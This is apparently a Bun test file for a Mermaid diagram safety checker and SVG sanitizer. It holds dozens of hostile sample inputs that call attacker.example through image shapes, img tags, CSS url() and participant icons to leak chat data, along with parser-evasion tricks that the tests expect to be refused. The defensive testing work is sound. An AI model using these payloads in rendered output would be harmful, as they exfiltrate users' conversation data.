// @ts-expect-error Bun provides this module to its test runner; the Next app
// intentionally does not include Bun's ambient types in its client tsconfig.
import { describe, expect, test } from "bun:test";

import { mermaidSourceIsSafe, sanitizeMermaidSvg } from "./mermaid-safety";

/* A Mermaid diagram that would load an outside image on render is shown as
   source instead; the finished SVG is scrubbed again before it hits the page. */

const ORIGINS = ["https://ai.fes.directory", "https://happy-otter-123.convex.cloud"];
const safe = (code: string) => mermaidSourceIsSafe(code, ORIGINS);

describe("mermaidSourceIsSafe", () => {
  test("ordinary diagrams render", () => {
    expect(safe("flowchart LR\n  A[Start] --> B{Is it hot?}\n  B -->|Yes| C[Call a tech]")).toBe(true);
    expect(safe("sequenceDiagram\n  Alice->>Bob: Hi\n  Note over Bob: data = 5")).toBe(true);
    expect(safe("flowchart LR\n  A --> B\n  style A fill:#f9f,stroke:#333")).toBe(true);
  });

  test("a less-than sign in a label is not a tag", () => {
    expect(safe("flowchart LR\n  A[cost < base] --> B[x < source]")).toBe(true);
    expect(safe("flowchart LR\n  A[\"if a < b then c\"] --> B")).toBe(true);
    // HTML doesn't read "< img" as a tag either.
    expect(safe("flowchart LR\n  A[\"< IMG/src='https://attacker.example/x'>\"]")).toBe(true);
  });

  test("a \\n line break is allowed on ordinary lines only", () => {
    expect(safe('flowchart LR\n  A["Line one\\nLine two"] --> B')).toBe(true);
    expect(safe('flowchart TD\n  A@{ label: "one\\ntwo" }')).toBe(false);
    expect(safe("flowchart LR\n  A --> B\n  style A fill:#f9f\\n")).toBe(false);
    expect(safe('%%{init: {"theme": "dark\\n"}}%%\nflowchart LR\n  A --> B')).toBe(false);
    expect(safe('---\ntitle: a\\nb\n---\nflowchart LR\n  A --> B')).toBe(false);
    expect(safe('flowchart LR\n  A["C:\\Temp"] --> B')).toBe(false);
  });

  test("sequence diagrams without icons or links render", () => {
    expect(safe("sequenceDiagram\n  participant T as Tech\n  T->>O: Check the properties of the unit\n  Note over O: link to PO later")).toBe(true);
    expect(safe('sequenceDiagram\nparticipant a as Alice\nproperties a: {"class": "internal-service-actor"}')).toBe(true);
  });

  test("a flowchart node may be called links or details", () => {
    expect(safe("flowchart LR\nlinks --> details")).toBe(true);
  });

  test("ordinary shape data renders", () => {
    expect(safe('flowchart TD\n  A@{ shape: rounded, label: "Hot, fast" }\n  B@{ shape: diam }')).toBe(true);
    expect(safe("flowchart TD\n  A@{\n    shape: rect\n    label: Compressor check\n  }")).toBe(true);
  });

  test("image shapes from our origins render", () => {
    expect(safe('flowchart TD\n  A@{ img: "https://happy-otter-123.convex.cloud/api/storage/x", label: "Unit" }')).toBe(true);
    expect(safe("flowchart TD\n  A@{ img: https://ai.fes.directory/logo.png }")).toBe(true);
  });

  for (const [why, code] of [
    ["foreign image shape", 'flowchart TD\n  A@{ img: "https://attacker.example/?q=chat", label: "x" }'],
    ["foreign image shape, single quotes", "flowchart TD\n  A@{ img: 'https://attacker.example/p.png' }"],
    ["foreign image shape, bare", "flowchart TD\n  A@{ img: https://attacker.example/p.png, h: 60 }"],
    ["quoted key", 'flowchart TD\n  A@{ "img": "https://attacker.example/p.png" }'],
    ["protocol-relative", 'flowchart TD\n  A@{ img: "//attacker.example/p.png" }'],
    ["escaped value", 'flowchart TD\n  A@{ img: "\\u0068ttps://attacker.example/p.png" }'],
    ["YAML block value", "flowchart TD\n  A@{ img: >-\n    https://attacker.example/p.png\n  }"],
    ["http look-alike", 'flowchart TD\n  A@{ img: "http://ai.fes.directory/p.png" }'],
    ["img tag in a label", 'flowchart LR\n  A["<img src=https://attacker.example/?q=x>"] --> B'],
    ["IMG tag, other casing", "flowchart LR\n  A[\"<IMG/src='https://attacker.example/x'>\"]"],
    ["svg image tag", 'flowchart LR\n  A["<image href=https://attacker.example/x>"]'],
    ["src attribute alone", 'flowchart LR\n  A["<span src = https://attacker.example>"]'],
    ["CSS url()", "flowchart LR\n  A --> B\n  style A fill:url(https://attacker.example/p.png)"],
    ["CSS @import", "flowchart LR\n  A --> B\n  classDef x @import 'https://attacker.example/s.css'"],
    ["init directive loosening the sanitizer still needs a tag", '%%{init: {"dompurifyConfig": {}}}%%\nflowchart LR\n  A["<img src=x>"]'],
    // Grok review of ad4af1d: decoded inside mermaid.render, before any scrub.
    ["escaped img key (YAML decodes \\u)", 'flowchart TD\n  A@{ "im\\u0067": "https://attacker.example/p.png" }'],
    ["escaped img key (YAML decodes \\x)", 'flowchart TD\n  A@{ "im\\x67": "https://attacker.example/p.png" }'],
    ["themeCSS with a CSS escape", '%%{init: {"themeCSS": ".node rect { fill: \\75 rl(https://attacker.example/t.png) }"}}%%\nflowchart LR\n  A --> B'],
    ["themeVariables in a directive", '%%{init: {"themeVariables": {"primaryColor": "red"}}}%%\nflowchart LR\n  A --> B'],
    ["CSS escape in a style line", "flowchart LR\n  A --> B\n  style A fill:\\75 rl(https://attacker.example/s.png)"],
    ["YAML alias as the image", 'flowchart TD\n  A@{ label: &u "https://attacker.example/p.png", img: *u }'],
    ["YAML explicit key", "flowchart TD\n  A@{\n  ? img\n  : https://attacker.example/p.png\n  }"],
    ["YAML tag", 'flowchart TD\n  A@{ img: !!str https://attacker.example/p.png }'],
    ["nested braces in shape data", 'flowchart TD\n  A@{ img: "https://ai.fes.directory/a.png", x: { img: "https://attacker.example/p.png" } }'],
    ["input image", 'flowchart LR\n  A["<input type=image src=https://attacker.example/i>"]'],
    // Grok review of 7629b0f: sequence participant icons are drawn as <image>.
    ["sequence participant icon", 'sequenceDiagram\nparticipant a as Alice\nproperties a: {"icon":"https://attacker.example/x.png"}'],
    ["icon key as an HTML entity", 'sequenceDiagram\nparticipant a as Alice\nproperties a: {"&#105;con":"https://attacker.example/x.png"}'],
    ["properties after a ; separator", 'sequenceDiagram\nparticipant a as Alice; properties a: {"icon":"//attacker.example/x.png"}'],
    ["PROPERTIES in capitals", 'sequenceDiagram\nparticipant a\nPROPERTIES a: {"icon":"https://attacker.example/x.png"}'],
    ["details reads page elements", "sequenceDiagram\nparticipant a\ndetails a: some-element-id"],
    ["actor links menu", 'sequenceDiagram\nparticipant a\nlinks a: {"Docs":"https://attacker.example/"}'],
    ["actor link", "sequenceDiagram\nparticipant a\nlink a: Docs @ https://attacker.example/"],
  ]) {
    test(`refused: ${why}`, () => {
      expect(safe(code)).toBe(false);
    });
  }
});

describe("sanitizeMermaidSvg", () => {
  test("drops foreign <image>, keeps ours, neutralises url() but not #fragments", () => {
    const svg = [
      '<svg><image href="https://attacker.example/a.png" width="10"/>',
      '<image xlink:href="https://ai.fes.directory/b.png"></image>',
      '<image href="data:image/png;base64,AAAA">x</image>',
      '<path marker-end="url(#arrow)" style="fill:url(https://attacker.example/c.png)"/></svg>',
    ].join("");
    const out = sanitizeMermaidSvg(svg, ORIGINS);
    expect(out).not.toContain("attacker.example");
    expect(out).not.toContain("data:image");
    expect(out).toContain('xlink:href="https://ai.fes.directory/b.png"');
    expect(out).toContain('marker-end="url(#arrow)"');
    expect(out).toContain("fill:none");
  });

  test("drops foreign <img> and external <use>", () => {
    const out = sanitizeMermaidSvg(
      [
        '<svg><foreignObject><div><img src="https://attacker.example/i.png"/></div></foreignObject>',
        '<img src="https://ai.fes.directory/ok.png">',
        '<use href="https://attacker.example/sprite.svg#a"/><use xlink:href="#local"/></svg>',
      ].join(""),
      ORIGINS,
    );
    expect(out).not.toContain("attacker.example");
    expect(out).toContain('src="https://ai.fes.directory/ok.png"');
    expect(out).toContain('xlink:href="#local"');
  });
});

describe("sequence actor statements after any whitespace", () => {
  // Grok review of 402b152: Mermaid's lexer skips every \\s character before
  // a statement, not just space and tab.
  const spaces = ["\u00a0", "\f", "\v", "\r", "\u2003", "\ufeff", "\u2028"];
  for (const ws of spaces) {
    const label = `U+${ws.charCodeAt(0).toString(16).padStart(4, "0")}`;
    test(`properties icon after ${label} is refused`, () => {
      expect(safe(`sequenceDiagram\nparticipant a as Alice\n${ws}properties a: {"icon":"https://attacker.example/x.png"}`)).toBe(false);
    });
    test(`links after ${label} and ; is refused`, () => {
      expect(safe(`sequenceDiagram\nparticipant a as Alice;${ws}links a: {"x":"https://attacker.example"}`)).toBe(false);
    });
  }
  test("a plain sequence diagram with an indented message still renders", () => {
    expect(safe("sequenceDiagram\n\u00a0 Alice->>Bob: check the properties link\n  Bob-->>Alice: ok")).toBe(true);
  });
});

describe("sequence actor statements without a line start", () => {
  // Grok review of a322fad: the lexer takes these keywords after any token.
  const cases: [string, string][] = [
    ["after sequenceDiagram on one line", 'sequenceDiagram properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after sequenceDiagram and a form feed", 'sequenceDiagram\fproperties a: {"icon":"https://attacker.example/x.png"}'],
    ["links after U+2028", 'sequenceDiagram\u2028links a: {"x":"https://attacker.example"}'],
    ["after end", 'sequenceDiagram\nloop x\nA->>B: hi\nend properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after an invalid <", 'sequenceDiagram\n<properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after an invalid /", 'sequenceDiagram\n/properties a: {"icon":"https://attacker.example/x.png"}'],
    ["after a stripped directive", '%%{init: {"theme":"base"}}%% properties a: {"icon":"https://attacker.example/x.png"}\nsequenceDiagram'],
    ["details anywhere", "sequenceDiagram details a: someId"],
    ["actor name with spaces", 'sequenceDiagram\nparticipant Alice Smith\nproperties Alice Smith: {"icon":"https://attacker.example/x.png"}'],
    ["link anywhere", "sequenceDiagram link a: Docs @ https://attacker.example"],
  ];
  for (const [name, code] of cases) test(`${name} is refused`, () => expect(safe(code)).toBe(false));
  test("plain properties still render", () => {
    expect(safe('sequenceDiagram\nparticipant a as Alice\nproperties a: {"class":"internal"}\na->>a: ok')).toBe(true);
  });
});

describe("text joined by Mermaid's directive removal", () => {
  // Grok review of 7fd6c8f: Mermaid strips %%{...}%% before lexing.
  const cases: [string, string][] = [
    ["properties%%{wrap}%%", 'sequenceDiagram\nparticipant a\nproperties%%{wrap}%% a: {"icon":"https://attacker.example/x.png"}'],
    ["links%%{wrap}%%", 'sequenceDiagram\nparticipant a\nlinks%%{wrap}%% a: {"x":"https://attacker.example"}'],
    ["sequence%%{wrap}%%Diagram", 'sequence%%{wrap}%%Diagram\nparticipant a\nproperties a: {"icon":"https://attacker.example/x.png"}'],
    ["img tag split by a directive", "flowchart LR\nA[\"<im%%{wrap}%%g src=https://attacker.example/x.png>\"]"],
    ["shape data split by a directive", 'flowchart LR\nA@%%{wrap}%%{ img: "https://attacker.example/x.png" }'],
    ["url( split by a directive", "flowchart LR\nA\nstyle A fill:ur%%{wrap}%%l(https://attacker.example/x.png)"],
  ];
  for (const [name, code] of cases) test(`${name} is refused`, () => expect(safe(code)).toBe(false));
  test("an ordinary init directive still renders", () => {
    expect(safe('%%{init: {"theme":"base"}}%%\nsequenceDiagram\nAlice->>Bob: hi')).toBe(true);
  });
});

describe("Mermaid's preprocessing order", () => {
  // Grok review of 45dcf18: front matter is removed before directives, so an
  // unclosed %%{ inside it changes what a raw directive-strip sees.
  test("an unclosed directive in front matter is refused", () => {
    const code = '---\nx: "%%{init"\n---\nsequenceDiagram\nparticipant Alice\nproperti%%{wrap}%%es Alice: {"icon":"https://attacker.example/a.png"}';
    expect(safe(code)).toBe(false);
  });
  test("an unclosed directive anywhere is refused", () => {
    expect(safe("flowchart LR\nA-->B\n%%{init: {\"theme\":\"base\"}")).toBe(false);
  });
  test("links statements are refused without the sequenceDiagram word", () => {
    expect(safe('---\ntitle: t\n---\nsequence%%{x}%%Diagram\nlinks a: {"x":"https://attacker.example"}')).toBe(false);
  });
  test("front matter with a title and an init directive still renders", () => {
    expect(safe('---\ntitle: Orders\n---\n%%{init: {"theme":"base"}}%%\nsequenceDiagram\n%% a comment\nAlice->>Bob: hi')).toBe(true);
  });
  test("a flowchart node named links still renders", () => {
    expect(safe("flowchart LR\nlinks --> details\ndetails --> properties")).toBe(true);
  });
});

describe("Mermaid's entity encoding before the lexer", () => {
  // Grok review of a2bc716: encodeEntities drops the last ';' of a style line
  // with a '#', joining "@;{" into shape data.
  test("shape data joined by a dropped ; is refused", () => {
    expect(safe('flowchart TD\nAstylex:#@;{ img: "https://attacker.example/x.png" }')).toBe(false);
  });
  test("classDef variant is refused", () => {
    expect(safe('flowchart TD\nAclassDefx:#@;{ img: "https://attacker.example/x.png" }')).toBe(false);
  });
  test("an ordinary style line with a color still renders", () => {
    expect(safe("flowchart TD\nA-->B\nstyle A fill:#f9f,stroke:#333;\nclassDef hot fill:#f96;")).toBe(true);
  });
});
